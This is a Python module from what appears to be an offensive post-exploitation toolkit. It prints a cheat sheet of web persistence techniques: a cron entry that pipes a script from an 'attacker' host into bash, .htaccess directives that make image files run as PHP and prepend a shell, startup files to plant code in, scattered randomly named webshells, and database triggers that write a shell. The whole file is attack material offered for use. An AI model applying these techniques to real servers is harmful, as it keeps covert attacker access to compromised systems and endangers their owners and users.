#!/usr/bin/env python3
# modules/post/persist.py - Web persistence ideas

from utils.color import green, cyan, yellow

def run():
    print(cyan("\n[+] Web Persistence"))

    print(yellow("\n[*] Cron / scheduled"))
    print(green("  * * * * * curl http://attacker/shell.sh | bash"))
    print(green("  * * * * * php -r '...'"))

    print(yellow("\n[*] .htaccess backdoor"))
    print(green("  AddType application/x-httpd-php .jpg"))
    print(green("  php_value auto_prepend_file /tmp/shell.php"))

    print(yellow("\n[*] Startup files"))
    print(green("  /etc/rc.local"))
    print(green("  ~/.bashrc / ~/.profile"))
    print(green("  /etc/crontab"))

    print(yellow("\n[*] Web root drop"))
    print(green("  keep a small webshell with random name"))
    print(green("  multiple copies in different dirs"))

    print(yellow("\n[*] Database backdoor"))
    print(green("  trigger / event / stored procedure that writes shell"))

if __name__ == "__main__":
    run()
